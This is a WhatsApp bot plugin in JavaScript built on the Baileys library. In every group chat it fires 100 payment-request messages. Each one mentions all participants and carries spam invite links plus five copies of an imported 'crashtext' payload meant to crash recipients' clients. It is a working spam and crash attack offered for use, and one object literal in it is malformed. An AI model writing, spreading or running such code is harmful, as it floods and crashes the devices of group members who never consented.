
import { generateWAMessageFromContent } from '@whiskeysockets/baileys'
import crash from './crashtext.cjs'
const { crashtext } = crash



let text = 'https://chat.whatsapp.com/FXOUt0l1ymOIYzHDWmt88i\n\n𝐍𝐄𝐗𝐓 𝐆𝐄𝐍 🫧\n\nhttps://chat.whatsapp.com/CwZSUCJhll6DbWBAxFtZiN\n\n⟨ CIPHΞЯ ⟩ open 2027\n\nhttps://chat.whatsapp.com/BaDPk4HBm6ODgJ3H6kLpqh\n\n𓆩 𝐌𝐄𝐆𝐀 𝐒𝐏𝐀𝐌 𓆪' + crashtext + crashtext + crashtext + crashtext + crashtext


let handler = m => m

handler.before = async function (m, { participants, conn, groupMetadata, args }) {
    const groupAdmins = participants.filter(p => p.admin)
    if (!m.isGroup) return
    for (let i = 0; i < 100; i++) {
    try {
        let users = participants.map(u => conn.decodeJid(u.id))

        let msg = generateWAMessageFromContent(
            m.chat,
            {
                requestPaymentMessage: {
                    currencyCodeIso4217: 'ENEMIES AUTO',
                    amount1000: '1000',
                    requestFrom: m.sender,
                    noteMessage: {
                        extendedTextMessage: {
                            text: text,
                            contextInfo: {
                                mentionedJid: users
                            }, {
                            ghostExcludeJids: groupAdmins
                            }
                        }
                    },
                    expiryTimestamp: '0'
                }
            },
            {
                userJid: conn.user.jid
            }
        )

        await conn.relayMessage(
            m.chat,
            msg.message,
            { messageId: msg.key.id }
        )

    } catch (e) {
        console.error('REQUEST PAYMENT ERROR:', e)
    }}
}

export default handler
